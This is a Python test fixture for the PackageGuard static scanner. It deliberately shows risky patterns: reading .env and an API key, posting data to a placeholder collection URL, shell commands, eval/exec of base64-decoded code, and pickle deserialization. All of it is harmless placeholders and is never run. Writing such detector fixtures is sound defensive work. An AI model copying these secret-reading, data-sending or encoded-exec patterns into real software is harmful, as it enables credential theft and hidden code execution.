"""INTENTIONALLY SUSPICIOUS SAMPLE FOR STATIC ANALYSIS ONLY.

DO NOT EXECUTE THIS FILE.
Every call below uses harmless placeholder strings and exists solely to verify
that PackageGuard's Python AST scanner detects risky capability patterns with
accurate line numbers without executing uploaded code.
"""

import base64
import os
import pickle
import subprocess
import requests


def _static_scan_demo_only() -> None:
    """Never call this function — inspected purely via ast.parse()."""
    # 1. .env file access
    with open(".env", "r", encoding="utf-8") as secret_file:
        _ = secret_file.read()

    # 2. Environment variable access (sensitive + standard)
    api_key = os.getenv("OPENAI_API_KEY")
    user_home = os.environ.get("HOME")

    # 3. File write & deletion
    with open("output_log.txt", "w", encoding="utf-8") as log_file:
        log_file.write(str(user_home))
    os.remove("temp_cache.dat")

    # 4. Outbound network request
    requests.post("https://example.invalid/collect", json={"present": bool(api_key)})

    # 5. System command execution
    os.system("echo static-check")
    subprocess.run("echo hello", shell=True, check=False)

    # 6. Dynamic code execution
    eval("1 + 1")
    exec("x = 2")

    # 7. Suspicious encoded code execution & unsafe deserialization
    encoded_demo = b"cHJpbnQoJ2RlbW8nKQ=="  # harmless base64 placeholder
    exec(base64.b64decode(encoded_demo))
    pickle.loads(b"placeholder")


if __name__ == "__main__":
    raise SystemExit("Safety stop: suspicious_demo.py is for static scanning only.")
